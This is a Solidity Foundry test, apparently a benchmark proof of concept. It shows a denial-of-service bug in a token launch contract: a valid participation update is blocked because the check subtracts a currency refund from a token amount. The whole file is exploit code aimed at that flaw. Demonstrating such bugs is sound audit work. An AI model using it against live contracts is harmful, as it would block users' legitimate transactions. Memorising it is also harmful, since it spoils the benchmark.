// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_191_L04_r1 is ExhibitHarness {
    function _setupPriceyGroup() internal {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 700 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), cfg, s);
        vm.stopPrank();
    }

    function _participate() internal {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 2000 * 10 ** currency.decimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPriceyGroup();

        _attacker(user1);
        _victim(address(launch));
        _measureToken(address(currency));

        // Legitimate state: user1 holds 1000 tokens (paid 2000 currency at 2:1)
        _participate();

        // Valid update: reduce to 800 tokens (>= min 700). Refund = 400 currency.
        // Buggy check: userTokenAmount(1000 tokens) - refund(400 currency) = 600 < 700 -> false revert.
        UpdateParticipationRequest memory upd = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: "newParticipationId0000000000000",
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 800 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(upd));

        vm.startPrank(user1);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.updateParticipation.selector, upd, sig)
        );
        vm.stopPrank();

        // The vulnerability exists iff this VALID update is blocked.
        assertFalse(ok, "valid update succeeded: no DoS");
    }
}
